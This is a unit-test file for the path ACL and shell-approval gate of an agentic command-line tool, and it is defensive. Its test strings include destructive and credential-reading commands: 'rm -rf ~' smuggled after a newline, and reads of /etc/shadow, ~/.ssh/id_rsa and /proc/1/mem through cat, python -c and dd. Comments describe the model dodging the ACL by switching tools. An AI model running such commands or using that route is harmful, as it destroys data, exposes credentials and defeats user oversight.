#!/usr/bin/env python3
"""Unit tests for the Path ACL (session-scoped allow/ask/deny).

Covers:
- PathAcl defaults: CWD allowed, $HOME reads allowed (explicit only), home
  dotfiles / /proc /sys /etc are `ask`, a read anywhere else is `ask`
  (confirmed once), a write anywhere else is denied, and the shared temp area
  is denied except this session's scratch dir (`/tmp/ollamaquery/pid-N`).
- Session overrides via add()/remove(), longest-prefix precedence.
- _path_acl_decision: ask -> non-TTY deny, hard-block of sensitive /proc files,
  and the "explicit home request only" rule (../ escapes stay denied).
- Shell command operand scan (run_command path awareness): cat /etc, cat /proc
  now require approval; CWD paths and rule-less paths are unaffected.
- Shell gate contracts: the home/root hard guard reaches wrappers, assignments,
  `find`/`xargs`, `env -S` and a sensitive `cd`; CWD leniency is not vacuous,
  follows `cd`, and refuses wrappers/`xargs`/shell `-c`; redirect targets use
  the full write policy.
- The session scratch dir: creation (0700), cleanup leaf-only, dead-PID sweep,
  shell leniency, plan-mode confinement, and the denial redirect.
- The /agentic acl command dispatch (list / allow / deny / remove / reset).
- fetch_url scheme guard: non-http(s) URLs (file://, ftp://, data:) are
  rejected so fetch cannot read local files and bypass the ACL.
"""

import contextlib
import io
import os
import shlex
import sys
import tempfile
import unittest
from unittest.mock import patch

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import ollamaquery2 as m

CWD = os.path.realpath(os.getcwd())
HOME = os.path.realpath(os.path.expanduser("~"))


class FakeCtx:
    auto_confirm = False

    def __init__(self):
        self.path_acl = m.PathAcl()


class TestPathAclDefaults(unittest.TestCase):
    def setUp(self):
        self.acl = m.PathAcl()

    def _ev(self, op, p):
        return self.acl.evaluate(op, os.path.realpath(os.path.expanduser(p)))

    def test_cwd_allowed(self):
        self.assertEqual(self._ev("read", CWD)[0], "allow")
        self.assertEqual(self._ev("read", CWD + "/sub/file.py")[0], "allow")
        self.assertEqual(self._ev("write", CWD + "/out.txt")[0], "allow")

    def test_home_explicit_read_allowed(self):
        self.assertEqual(self._ev("read", HOME + "/notes.txt")[0], "allow")

    def test_home_dotfile_ask(self):
        decision, rule = self._ev("read", HOME + "/.ssh/id_rsa")
        self.assertEqual(decision, "ask")
        self.assertEqual(rule["kind"], "home_dotfile")
        decision, rule = self._ev("write", HOME + "/.vimrc")
        self.assertEqual(decision, "ask")
        self.assertEqual(rule["kind"], "home_dotfile")

    def test_system_paths_ask_for_read(self):
        for p in ("/proc/self/cgroup", "/sys/fs/cgroup", "/etc/passwd"):
            self.assertEqual(self._ev("read", p)[0], "ask", p)

    def test_system_paths_deny_for_write(self):
        for p in ("/proc/x", "/sys/x", "/etc/passwd"):
            self.assertEqual(self._ev("write", p)[0], "deny", p)

    def test_other_outside_reads_ask(self):
        # Outside CWD/$HOME a read is confirmed once (never silently denied):
        # a deny there would only push the model to `cat`, which the same ACL
        # cannot gate. Writes stay denied. The shared temp area is the one
        # exception: it is denied outright (see TestScratchDir).
        self.assertEqual(self._ev("read", "/var/log/syslog")[0], "ask")
        self.assertIsNone(self._ev("read", "/var/log/syslog")[1])

    def test_other_outside_writes_denied(self):
        self.assertEqual(self._ev("write", "/var/log/syslog")[0], "deny")
        self.assertEqual(self._ev("write", "/opt/aq-out.txt")[0], "deny")


class TestPathAclOverrides(unittest.TestCase):
    def setUp(self):
        self.acl = m.PathAcl()

    def test_session_allow_overrides_default_ask(self):
        self.acl.add("read", "allow", "/etc", source="session")
        self.assertEqual(self.acl.evaluate("read", "/etc/passwd")[0], "allow")
        self.assertEqual(self.acl.evaluate("read", "/etc/nginx/conf.d/x")[0], "allow")

    def test_session_deny_overrides_default_ask(self):
        self.acl.add("read", "deny", "/proc", source="session")
        self.assertEqual(self.acl.evaluate("read", "/proc/cpuinfo")[0], "deny")
        # /sys unaffected
        self.assertEqual(self.acl.evaluate("read", "/sys/kernel")[0], "ask")

    def test_longest_prefix_wins(self):
        self.acl.add("read", "ask", "/etc", source="default")
        self.acl.add("read", "allow", "/etc/nginx", source="session")
        self.assertEqual(self.acl.evaluate("read", "/etc/nginx/conf.d/x")[0], "allow")
        self.assertEqual(self.acl.evaluate("read", "/etc/passwd")[0], "ask")

    def test_remove_and_reset(self):
        self.acl.add("read", "allow", "/etc", source="session")
        self.acl.remove("/etc")
        self.assertEqual(self.acl.evaluate("read", "/etc/passwd")[0], "ask")
        self.acl.add("read", "deny", "/proc", source="session")
        self.acl.reset()
        self.assertEqual(self.acl.evaluate("read", "/proc/cpuinfo")[0], "ask")


class TestScratchDir(unittest.TestCase):
    """The session scratch dir is the one writable place outside CWD/$HOME."""

    def setUp(self):
        self.acl = m.PathAcl()
        self.scratch = m._scratch_root()

    def _ev(self, op, p):
        return self.acl.evaluate(op, os.path.realpath(os.path.expanduser(p)))

    def test_scratch_is_created_private(self):
        import stat
        self.assertTrue(os.path.isdir(self.scratch))
        self.assertEqual(stat.S_IMODE(os.stat(self.scratch).st_mode), 0o700)
        self.assertEqual(os.path.dirname(self.scratch), m.SCRATCH_PARENT)

    def test_scratch_read_and_write_allowed_without_a_session_grant(self):
        decision, rule = self._ev("write", self.scratch + "/build/out.o")
        self.assertEqual(decision, "allow")
        self.assertEqual(rule["source"], "default")
        self.assertEqual(self._ev("read", self.scratch + "/build/out.o")[0], "allow")

    def test_rest_of_the_temp_area_is_denied(self):
        for p in ("/tmp/x", m.SCRATCH_PARENT, m.SCRATCH_PARENT + "/pid-1/x"):
            self.assertEqual(self._ev("read", p)[0], "deny", p)
            self.assertEqual(self._ev("write", p)[0], "deny", p)
        parent_rule = self._ev("read", "/tmp/x")[1]
        self.assertEqual(parent_rule["kind"], "temp_root")

    def test_scratch_allow_beats_the_temp_deny_regardless_of_order(self):
        # The defaults install the deny first; longest-prefix must still win.
        self.assertLess(len(self._ev("read", "/tmp/x")[1]["path"]),
                        len(self._ev("write", self.scratch + "/a")[1]["path"]))
        # A re-added deny first must not change the answer either.
        self.acl.rules.reverse()
        self.assertEqual(self._ev("write", self.scratch + "/a")[0], "allow")

    def test_cwd_under_the_temp_area_stays_usable(self):
        """`cd /tmp/proj && python3 ollamaquery2.py` must not lock the session out."""
        with tempfile.TemporaryDirectory(dir="/tmp") as td:
            cwd = os.getcwd()
            os.chdir(td)
            try:
                acl = m.PathAcl()
                self.assertEqual(acl.evaluate("write", os.path.join(td, "a.txt"))[0], "allow")
                self.assertEqual(acl.evaluate("read", os.path.join(td, "a.txt"))[0], "allow")
                # Everything else in /tmp is still denied.
                self.assertEqual(acl.evaluate("read", "/tmp/elsewhere")[0], "deny")
            finally:
                os.chdir(cwd)

    def test_reset_restores_the_scratch_dir(self):
        self.acl.add("write", "deny", self.scratch, source="session")
        self.assertEqual(self._ev("write", self.scratch + "/a")[0], "deny")
        self.acl.reset()
        self.assertEqual(self._ev("write", self.scratch + "/a")[0], "allow")

    def test_session_deny_on_the_scratch_dir_wins(self):
        self.acl.add("write", "deny", self.scratch, source="session")
        self.assertEqual(self._ev("write", self.scratch + "/a")[0], "deny")

    def test_session_deny_on_a_scratch_subdirectory_is_scoped(self):
        self.acl.add("write", "deny", self.scratch + "/secret", source="session")
        self.assertEqual(self._ev("write", self.scratch + "/secret/a")[0], "deny")
        self.assertEqual(self._ev("write", self.scratch + "/other/a")[0], "allow")

    def test_plan_strict_confines_the_scratch_dir(self):
        ctx = FakeCtx()
        ctx.plan_mode = True
        ctx.plan_run = False
        decision, msg = m._path_acl_decision(ctx, "read", self.scratch + "/a",
                                             tool="read_file")
        self.assertEqual(decision, "deny")
        self.assertIn("strict plan mode is confined to", msg)
        # An explicit session read grant still works (spill paging).
        with tempfile.TemporaryDirectory() as outside:
            ctx.path_acl.add("read", "allow", outside, source="session")
            decision, msg = m._path_acl_decision(ctx, "read", outside + "/p.txt",
                                                 tool="read_file")
        self.assertEqual(decision, "allow")

    def test_prompt_and_map_name_the_scratch_dir(self):
        allowed = " ".join(self.acl.allowed_lines())
        self.assertIn(self.scratch, allowed)
        self.assertIn("wiped at exit", allowed)
        full = " ".join(self.acl.describe())
        self.assertIn(self.scratch, full)
        self.assertIn("shared temp area", full)

    def test_tmp_denial_redirects_to_the_scratch_dir(self):
        ctx = FakeCtx()
        decision, msg = m._path_acl_decision(ctx, "write", "/tmp/x", tool="write_file")
        self.assertEqual(decision, "deny")
        self.assertIn("deny /tmp", msg)
        self.assertIn(f"for temporary files use {self.scratch}", msg)
        self.assertIn("path_policy", msg)

    def test_shell_leniency_covers_the_scratch_dir_only(self):
        ctx = FakeCtx()
        with patch.object(m.PathAcl, "prompt", side_effect=AssertionError("scratch must not prompt")):
            res = m.check_shell_approval(f"rm -rf {self.scratch}/build", ctx=ctx)
        self.assertTrue(res["approved"], res.get("message"))
        with patch("sys.stdin.isatty", return_value=False):
            res = m.check_shell_approval("rm -rf /tmp/build", ctx=ctx)
        self.assertFalse(res["approved"])

    def test_relative_operand_does_not_borrow_the_scratch_leniency(self):
        nodes = m._shell_breakdown("rm -rf ../outside")
        self.assertFalse(m._shell_all_operands_inside_cwd(
            nodes, extra_roots=[self.scratch]))

    def test_write_file_in_the_scratch_dir_needs_no_confirmation(self):
        reg = m.ToolRegistry(ctx=FakeCtx())
        target = os.path.join(self.scratch, "work", "a.txt")
        with patch.object(m.ToolRegistry, "_prompt_confirm",
                          side_effect=AssertionError("scratch must not prompt")):
            result = reg.execute("write_file", {"file_path": target, "content": "x"})
        self.assertTrue(result["success"], result.get("error"))
        self.assertTrue(os.path.exists(target))

    def test_write_file_outside_the_scratch_dir_still_confirms(self):
        reg = m.ToolRegistry(ctx=FakeCtx())
        with patch.object(m.ToolRegistry, "_prompt_confirm", return_value=False) as mocked:
            result = reg.execute("write_file", {"file_path": "outside.txt", "content": "x"})
        self.assertFalse(result["success"])
        self.assertIn("Cancelled by user", result["error"])
        mocked.assert_called_once()

    def test_a_symlink_inside_the_scratch_dir_is_not_exempt(self):
        link = os.path.join(self.scratch, "escape-link")
        try:
            if os.path.lexists(link):
                os.unlink(link)
            os.symlink(os.path.join(CWD, "escape.txt"), link)
        except (OSError, NotImplementedError):
            self.skipTest("symlinks unavailable")
        reg = m.ToolRegistry(ctx=FakeCtx())
        try:
            with patch.object(m.ToolRegistry, "_prompt_confirm", return_value=False) as mocked:
                reg.execute("write_file", {"file_path": link, "content": "x"})
            mocked.assert_called_once()
        finally:
            os.unlink(link)

    def test_cleanup_removes_the_leaf_and_keeps_the_parent(self):
        leaf = tempfile.mkdtemp(prefix="pid-", dir=m.SCRATCH_PARENT)
        with open(os.path.join(leaf, "artifact.bin"), "w") as f:
            f.write("x")
        saved = list(m._scratch_root_cache)
        m._scratch_root_cache[:] = [leaf]
        try:
            m._cleanup_scratch_dir()
        finally:
            m._scratch_root_cache[:] = saved
        self.assertFalse(os.path.exists(leaf))
        self.assertTrue(os.path.isdir(m.SCRATCH_PARENT))

    def test_sweep_keeps_live_sessions_and_removes_dead_ones(self):
        dead = os.path.join(m.SCRATCH_PARENT, "pid-999999")
        alive = os.path.join(m.SCRATCH_PARENT, f"pid-{os.getpid()}")
        os.makedirs(dead, exist_ok=True)
        os.makedirs(alive, exist_ok=True)
        try:
            with patch.object(m, "_pid_alive", side_effect=lambda pid: pid != 999999):
                m._sweep_dead_scratch_dirs()
            self.assertFalse(os.path.exists(dead))
            self.assertTrue(os.path.isdir(alive))
        finally:
            import shutil
            shutil.rmtree(dead, ignore_errors=True)
            shutil.rmtree(alive, ignore_errors=True)


class TestScratchPresetPaths(unittest.TestCase):
    """`scratch`: the project is read-only, the session scratch is the write root."""

    def setUp(self):
        self.ctx = FakeCtx()
        self.ctx.preset = "scratch"
        self.ctx.plan_mode = False
        self.ctx.plan_run = False
        self.scratch = m._scratch_root()

    def _decide(self, op, path, raw=None):
        real = os.path.realpath(os.path.expanduser(path))
        return m._path_acl_decision(self.ctx, op, real, tool="probe",
                                    raw_path=raw if raw is not None else path)

    def test_writes_are_allowed_only_under_the_scratch(self):
        decision, msg = self._decide("write", os.path.join(self.scratch, "draft", "a.txt"))
        self.assertEqual((decision, msg), ("allow", None))
        for target in (os.path.join(CWD, "out.txt"), "/tmp/x", "~/.bashrc", "/etc/hosts"):
            with self.subTest(target=target):
                decision, msg = self._decide("write", target)
                self.assertEqual(decision, "deny")
                self.assertIn("writes only under the session scratch", msg)

    def test_the_project_is_read_only_even_inside_cwd(self):
        """A CWD write must be refused: the plan-like stance never writes the project."""
        self.assertEqual(m._acl_soft_decision(
            self.ctx, "write", os.path.join(CWD, "out.txt"))[0], "deny")
        self.assertEqual(m._acl_soft_decision(
            self.ctx, "write", os.path.join(self.scratch, "a"))[0], "allow")

    def test_reads_stay_confined_to_the_project_and_the_scratch(self):
        self.assertEqual(self._decide("read", os.path.join(CWD, "a.txt"))[0], "allow")
        # The preset must be able to read back a draft it wrote, or the draft
        # is unusable.
        self.assertEqual(self._decide("read", os.path.join(self.scratch, "a.txt"))[0],
                         "allow")
        self.assertEqual(self._decide("read", "~/.ssh/id_rsa")[0], "deny")

    def test_a_session_deny_on_the_scratch_still_wins(self):
        self.ctx.path_acl.add("write", "deny", self.scratch, source="session")
        decision, _msg = self._decide("write", os.path.join(self.scratch, "a"))
        self.assertEqual(decision, "deny")

    def test_the_read_preset_does_not_get_the_write_grant(self):
        """The carve-out is gated on the preset, not on strict confinement."""
        self.ctx.preset = "read"
        self.ctx.plan_mode = True
        self.assertFalse(m.scratch_writes_allowed(self.ctx))
        self.assertEqual(self._decide("write", os.path.join(self.scratch, "a"))[0],
                         "deny")

    def test_the_map_names_the_scratch_as_the_only_write_root(self):
        full = " ".join(self.ctx.path_acl.describe(plan_strict=True, scratch_writes=True))
        self.assertIn(self.scratch, full)
        self.assertIn("read+write", full)
        self.assertIn("every write outside the scratch", full)
        # `read` keeps its literal no-write promise.
        read_map = " ".join(self.ctx.path_acl.describe(plan_strict=True,
                                                       scratch_writes=False))
        self.assertIn("every write", read_map)
        self.assertNotIn(self.scratch, read_map)

    def test_path_policy_reports_the_scratch_verdict(self):
        reg = m.ToolRegistry(ctx=self.ctx)
        inside = reg.execute("path_policy", {"path": os.path.join(self.scratch, "a"),
                                             "op": "write"})
        self.assertIn("ALLOW", inside["output"])
        outside = reg.execute("path_policy", {"path": "out.txt", "op": "write"})
        self.assertIn("DENY", outside["output"])
        self.assertIn("only write root is the session scratch", outside["output"])

    def test_the_write_tools_never_prompt_in_this_preset(self):
        reg = m.ToolRegistry(ctx=self.ctx)
        target = os.path.join(self.scratch, "draft.txt")
        with patch.object(m.ToolRegistry, "_prompt_confirm",
                          side_effect=AssertionError("scratch preset must not prompt")):
            ok = reg.execute("write_file", {"file_path": target, "content": "draft"})
            denied = reg.execute("write_file",
                                 {"file_path": os.path.join(CWD, "nope.txt"),
                                  "content": "x"})
        self.assertTrue(ok["success"], ok.get("error"))
        read_back = reg.execute("read_file", {"file_path": target})
        self.assertTrue(read_back["success"], read_back.get("error"))
        self.assertIn("draft", read_back["output"])
        self.assertFalse(denied["success"])
        self.assertIn("[path ACL denied]", denied["error"])
        self.assertFalse(os.path.exists(os.path.join(CWD, "nope.txt")))

    def test_a_hallucinated_shell_command_is_disabled_by_the_backstop(self):
        reg = m.ToolRegistry(ctx=self.ctx)
        with patch.object(m.ToolRegistry, "_prompt_confirm",
                          side_effect=AssertionError("no prompt for a hidden tool")):
            result = reg.execute("run_command", {"command": "touch nope.txt"})
        self.assertFalse(result["success"])
        self.assertIn("disabled in the scratch preset", result["error"])
        self.assertFalse(os.path.exists("nope.txt"))


class TestScratchRetention(unittest.TestCase):
    """`/agentic scratch keep` controls end-of-session retention."""

    def setUp(self):
        self.saved_override = m._scratch_keep_override[0]
        self.saved_env = os.environ.pop(m.SCRATCH_KEEP_ENV, None)
        m._scratch_keep_override[0] = None

    def tearDown(self):
        m._scratch_keep_override[0] = self.saved_override
        if self.saved_env is not None:
            os.environ[m.SCRATCH_KEEP_ENV] = self.saved_env
        else:
            os.environ.pop(m.SCRATCH_KEEP_ENV, None)

    def test_environment_is_the_default_and_the_override_wins(self):
        os.environ[m.SCRATCH_KEEP_ENV] = "1"
        self.assertTrue(m.scratch_keep_requested())
        m.set_scratch_keep(False)
        self.assertFalse(m.scratch_keep_requested())
        m.set_scratch_keep(None)
        self.assertTrue(m.scratch_keep_requested())

    def test_command_sets_status_and_reset(self):
        loop = _loop()
        with contextlib.redirect_stderr(io.StringIO()):
            loop._handle_agentic_scratch(['/agentic', 'scratch', 'keep', 'on'])
        self.assertTrue(m.scratch_keep_requested())
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            loop._handle_agentic_scratch(['/agentic', 'scratch', 'keep', 'status'])
        self.assertIn("KEEP (session override)", err.getvalue())
        with contextlib.redirect_stderr(io.StringIO()):
            loop._handle_agentic_scratch(['/agentic', 'scratch', 'keep', 'off'])
        self.assertFalse(m.scratch_keep_requested())
        with contextlib.redirect_stderr(io.StringIO()):
            loop._handle_agentic_scratch(['/agentic', 'scratch', 'keep', 'reset'])
        self.assertIsNone(m._scratch_keep_override[0])

    def test_cleanup_honours_the_runtime_decision(self):
        # A real `pid-<n>` leaf, so cleanup also exercises the dead-PID sweep:
        # the marker is what makes a kept leaf survive the next session.
        leaf = os.path.join(m.SCRATCH_PARENT, "pid-999999")
        os.makedirs(leaf, exist_ok=True)
        with open(os.path.join(leaf, "artifact.bin"), "w") as f:
            f.write("x")
        saved_cache = list(m._scratch_root_cache)
        m._scratch_root_cache[:] = [leaf]
        try:
            with patch.object(m, "_pid_alive", side_effect=lambda _pid: False), \
                 contextlib.redirect_stderr(io.StringIO()):
                m.set_scratch_keep(True)
                m._cleanup_scratch_dir()
            self.assertTrue(os.path.isdir(leaf))
            self.assertTrue(os.path.exists(
                os.path.join(leaf, m.SCRATCH_KEEP_MARKER)))
            # The next session's sweep must not delete what the user kept.
            with patch.object(m, "_pid_alive", side_effect=lambda _pid: False):
                m._sweep_dead_scratch_dirs()
            self.assertTrue(os.path.isdir(leaf))
            with contextlib.redirect_stderr(io.StringIO()):
                m.set_scratch_keep(False)
                m._cleanup_scratch_dir()
            self.assertFalse(os.path.exists(leaf))
        finally:
            m._scratch_root_cache[:] = saved_cache
            import shutil
            shutil.rmtree(leaf, ignore_errors=True)

    def test_the_status_line_follows_the_decision(self):
        loop = _loop()
        m.set_scratch_keep(True)
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            loop.run_handle_agentic('/agentic scratch')
        self.assertIn("KEPT at session exit", err.getvalue())
        m.set_scratch_keep(False)
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            loop.run_handle_agentic('/agentic scratch')
        self.assertIn("removed at session exit", err.getvalue())


class TestRawHomeExplicit(unittest.TestCase):
    def test_explicit_home_requests(self):
        self.assertTrue(m._raw_is_home_explicit("~/notes.txt"))
        self.assertTrue(m._raw_is_home_explicit(HOME + "/notes.txt"))

    def test_relative_escapes_not_explicit(self):
        self.assertFalse(m._raw_is_home_explicit("../etc/passwd"))
        self.assertFalse(m._raw_is_home_explicit("notes.txt"))
        self.assertFalse(m._raw_is_home_explicit(None))


class TestPathAclDecision(unittest.TestCase):
    def setUp(self):
        self.ctx = FakeCtx()

    def test_system_read_ask_denied_nontty(self):
        decision, msg = m._path_acl_decision(self.ctx, "read", "/proc/version",
                                             tool="read_file", raw_path="/proc/version")
        self.assertEqual(decision, "deny")
        self.assertIn("denied by path ACL rule", msg)

    def test_system_read_allowed_after_session(self):
        self.ctx.path_acl.add("read", "allow", "/proc", source="session")
        decision, msg = m._path_acl_decision(self.ctx, "read", "/proc/version",
                                             tool="read_file", raw_path="/proc/version")
        self.assertEqual(decision, "allow")

    def test_relative_escape_into_home_denied(self):
        # ../etc/passwd resolves under $HOME but is not an explicit home request.
        rp = os.path.realpath(os.path.join(os.path.dirname(CWD), "etc", "passwd"))
        decision, msg = m._path_acl_decision(self.ctx, "read", rp,
                                             tool="read_file", raw_path="../etc/passwd")
        self.assertEqual(decision, "deny")

    def test_home_read_allowed_when_explicit(self):
        decision, _ = m._path_acl_decision(self.ctx, "read", HOME + "/notes.txt",
                                           tool="read_file", raw_path=HOME + "/notes.txt")
        self.assertEqual(decision, "allow")

    def test_prompt_y_allows_once_without_installing_a_rule(self):
        """`y` must not behave like `s`: no session rule, only this access."""
        rule_count = len(self.ctx.path_acl.rules)
        with patch("sys.stdin.isatty", return_value=True), \
                patch("builtins.input", return_value="y"):
            decision, msg = m._path_acl_decision(
                self.ctx, "read", "/var/lib/aq-once.log",
                tool="read_file", raw_path="/var/lib/aq-once.log")
        self.assertEqual(decision, "allow")
        self.assertIsNone(msg)
        self.assertEqual(len(self.ctx.path_acl.rules), rule_count)
        self.assertEqual(
            self.ctx.path_acl.evaluate("read", "/var/lib/aq-once.log")[0], "ask")

    def test_prompt_y_on_a_prefix_rule_does_not_open_the_whole_rule(self):
        """A `y` on the /etc ask rule must not install `allow read /etc`."""
        with patch("sys.stdin.isatty", return_value=True), \
                patch("builtins.input", return_value="y"):
            decision, _ = m._path_acl_decision(
                self.ctx, "read", "/etc/passwd", tool="read_file",
                raw_path="/etc/passwd")
        self.assertEqual(decision, "allow")
        self.assertEqual(self.ctx.path_acl.evaluate("read", "/etc/shadow")[0], "ask")

    def test_project_files_named_like_proc_entries_are_not_hard_blocked(self):
        """The hard block is /proc and /sys only, not an ordinary basename."""
        for path in ("/project/docs/maps", "/project/src/mem",
                     "/project/tests/environ", "/project/data/smaps"):
            self.assertFalse(m._is_blocked_system_file(path), path)
        for path in ("/proc/self/maps", "/proc/1/mem", "/proc/self/environ",
                     "/proc/kcore", "/sys/kernel/maps"):
            self.assertTrue(m._is_blocked_system_file(path), path)

    def test_read_file_reads_a_project_file_named_maps(self):
        with tempfile.TemporaryDirectory() as td:
            old_cwd = os.getcwd()
            os.chdir(td)
            try:
                os.makedirs("docs")
                with open(os.path.join("docs", "maps"), "w", encoding="utf-8") as f:
                    f.write("project map\n")
                reg = m.ToolRegistry(ctx=self.ctx)
                result = reg.execute("read_file", {"file": "docs/maps"})
                self.assertTrue(result["success"], msg=result.get("error"))
                self.assertIn("project map", result["output"])
            finally:
                os.chdir(old_cwd)

    def test_sensitive_virtual_file_hard_blocked(self):
        decision, msg = m._path_acl_decision(self.ctx, "read", "/proc/1/mem",
                                             tool="read_file", raw_path="/proc/1/mem")
        self.assertEqual(decision, "deny")
        self.assertIn("System file blocked", msg)

    def test_write_to_system_path_denied(self):
        decision, msg = m._path_acl_decision(self.ctx, "write", "/etc/passwd",
                                             tool="write_file", raw_path="/etc/passwd")
        self.assertEqual(decision, "deny")

    def test_outside_read_not_granted_names_the_remedy(self):
        # Non-TTY: the implicit ask cannot be answered, so it denies — but the
        # message must name the remedy and forbid the tool-switching workaround,
        # otherwise the model tries `cat` then `python -c`.
        decision, msg = m._path_acl_decision(self.ctx, "read", "/var/lib/aq-probe.log",
                                             tool="read_file",
                                             raw_path="/var/lib/aq-probe.log")
        self.assertEqual(decision, "deny")
        self.assertIn("path_policy", msg)
        self.assertIn("run_command", msg)

    def test_outside_read_granted_adds_session_allow(self):
        # Real prompt path (TTY + "s" = allow for the session): the grant must
        # add a session allow rule for that path so the next read is silent.
        with patch("sys.stdin.isatty", return_value=True), \
                patch("builtins.input", return_value="s"):
            decision, msg = m._path_acl_decision(self.ctx, "read", "/var/lib/granted.log",
                                                 tool="read_file",
                                                 raw_path="/var/lib/granted.log")
        self.assertEqual(decision, "allow")
        self.assertIsNone(msg)
        self.assertEqual(self.ctx.path_acl.evaluate("read", "/var/lib/granted.log")[0], "allow")

    def test_outside_write_denied_without_prompt(self):
        with patch.object(m.PathAcl, "prompt", side_effect=AssertionError("write must not prompt")):
            decision, msg = m._path_acl_decision(self.ctx, "write", "/opt/out.txt",
                                                 tool="write_file", raw_path="/opt/out.txt")
        self.assertEqual(decision, "deny")
        self.assertIn("write outside", msg)
        # The denial redirects to the scratch dir instead of leaving a dead end.
        self.assertIn(m._scratch_root(), msg)


class TestShellOperandRealpath(unittest.TestCase):
    def test_flags_and_bare_words(self):
        self.assertIsNone(m._shell_operand_realpath("-r"))
        self.assertIsNone(m._shell_operand_realpath("hello"))
        self.assertIsNone(m._shell_operand_realpath("FOO=bar"))

    def test_relative_and_absolute(self):
        self.assertEqual(m._shell_operand_realpath("file.txt"),
                         os.path.realpath(os.path.join(os.getcwd(), "file.txt")))
        self.assertEqual(m._shell_operand_realpath("/etc/passwd"), "/etc/passwd")

    def test_redirect_attached(self):
        self.assertEqual(m._shell_operand_realpath(">>/etc/foo"), "/etc/foo")

    def test_glob_uses_base(self):
        self.assertEqual(m._shell_operand_realpath("/etc/*.conf"), "/etc")


class TestShellAclScan(unittest.TestCase):
    def setUp(self):
        self.ctx = FakeCtx()

    def test_cat_system_path_blocked(self):
        res = m.check_shell_approval("cat /etc/passwd", ctx=self.ctx)
        self.assertFalse(res["approved"])
        self.assertIn("path ACL", res["message"])

    def test_cat_proc_blocked(self):
        res = m.check_shell_approval("cat /proc/self/cgroup", ctx=self.ctx)
        self.assertFalse(res["approved"])

    def test_sensitive_proc_hard_blocked(self):
        res = m.check_shell_approval("cat /proc/1/mem", ctx=self.ctx)
        self.assertFalse(res["approved"])
        self.assertIn("System file blocked", res["message"])

    def test_cwd_file_allowed(self):
        probe = os.path.join(CWD, "acl_probe.txt")
        with open(probe, "w") as f:
            f.write("x")
        try:
            res = m.check_shell_approval(f"cat acl_probe.txt", ctx=self.ctx)
            self.assertTrue(res["approved"])
        finally:
            os.remove(probe)

    def test_ruleless_path_deferred(self):
        res = m.check_shell_approval("ls /var/log", ctx=self.ctx)
        self.assertTrue(res["approved"])

    def test_plain_command_unaffected(self):
        res = m.check_shell_approval("echo hi", ctx=self.ctx)
        self.assertTrue(res["approved"])

    def test_allow_after_session(self):
        self.ctx.path_acl.add("read", "allow", "/etc", source="session")
        res = m.check_shell_approval("cat /etc/hosts", ctx=self.ctx)
        self.assertTrue(res["approved"])


class TestShellCodeBlobScan(unittest.TestCase):
    """Absolute paths hidden inside code blobs (`python3 -c`, `sh -c`) are seen.

    Before this pass the whole `-c` argument was one opaque token that only
    resolved to a meaningless CWD-relative path, so `python3 -c
    "open('/etc/passwd')"` was auto-approved while `cat /etc/passwd` was
    blocked — the model's documented escape route (read_file → cat → python).
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_python_c_read_of_etc_denied(self):
        res = self._scan("python3 -c \"print(open('/etc/passwd').read())\"")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn("path ACL", res["reason"])

    def test_sh_c_read_of_etc_denied(self):
        res = self._scan("sh -c 'cat /etc/passwd'")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_dd_assignment_operand_denied(self):
        res = self._scan("dd if=/etc/shadow of=/tmp/x")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_tilde_path_inside_code_denied(self):
        res = self._scan("python3 -c \"print(open('~/.ssh/id_rsa').read())\"")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_sensitive_virtual_file_in_code_hard_blocked(self):
        res = self._scan("python3 -c \"print(open('/proc/1/mem').read())\"")
        self.assertIsNotNone(res)
        self.assertIn("System file blocked", res["reason"])

    def test_end_to_end_gate_blocks_python_code(self):
        res = m.check_shell_approval(
            "python3 -c \"print(open('/etc/passwd').read())\"", ctx=self.ctx)
        self.assertFalse(res["approved"])

    def test_commit_message_mentioning_etc_not_scanned(self):
        # Prose that names a path without touching it must not prompt.
        self.assertIsNone(self._scan("git commit -m 'fix /etc handling'"))

    def test_code_path_without_rule_not_flagged(self):
        # A path with no explicit rule is left to the shell gate / file tools:
        # the code-blob scan must not invent a rule for it.
        self.assertIsNone(self._scan("python3 -c \"print(open('/var/log/aq/x').read())\""))

    def test_tmp_deny_is_visible_to_the_code_blob_scan(self):
        """`python3 -c "open('/tmp/x','w')"` must be denied by the temp-area rule."""
        res = self._scan("python3 -c \"print(open('/tmp/x').read())\"")
        self.assertIsNotNone(res)
        self.assertIn("deny /tmp", res["reason"])
        self.assertIn(m._scratch_root(), res["reason"])

    def test_url_not_treated_as_path(self):
        self.assertIsNone(self._scan("curl -o out.html https://example.com/a/b"))


class TestShellNewlineSeparator(unittest.TestCase):
    """A newline splits commands exactly like `;` (C1).

    `_shell_tokenize` treated `\\n` as ordinary whitespace while `shell=True`
    treats it as a command separator, so `echo hi\\nrm -rf ~` was one node whose
    head was `echo`: the `echo *` allow rule matched the whole line and the
    home guard never saw the `rm`.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _patterns(self, command):
        verdict = m.shell_check_command(command, m.DEFAULT_SHELL_PERMISSION)
        return [node["pattern"] for node in verdict["nodes"]]

    def test_second_line_is_a_node_of_its_own(self):
        self.assertEqual(self._patterns("echo hi\nrm -rf /tmp/x"),
                         ["echo hi", "rm -rf /tmp/x"])

    def test_destructive_second_line_hits_the_home_guard(self):
        res = m.check_shell_approval("echo hi\nrm -rf ~", ctx=self.ctx)
        self.assertFalse(res["approved"])
        self.assertIn("BLOCKED (rejected)", res["message"])

    def test_destructive_second_line_hits_the_home_guard_behind_an_allow_head(self):
        # The exact reproduced case: `echo *` is allow, so nothing but the
        # newline split can put `rm` in front of the home guard.
        res = m.check_shell_approval("echo hi\nrm -rf $HOME", ctx=self.ctx)
        self.assertFalse(res["approved"])

    def test_crlf_is_a_single_separator(self):
        self.assertEqual(self._patterns("echo hi\r\nrm -rf /tmp/x"),
                         ["echo hi", "rm -rf /tmp/x"])

    def test_multiple_lines_are_all_gated(self):
        self.assertEqual(self._patterns("ls\npwd\necho done"),
                         ["ls", "pwd", "echo done"])

    def test_backslash_continuation_is_not_a_separator(self):
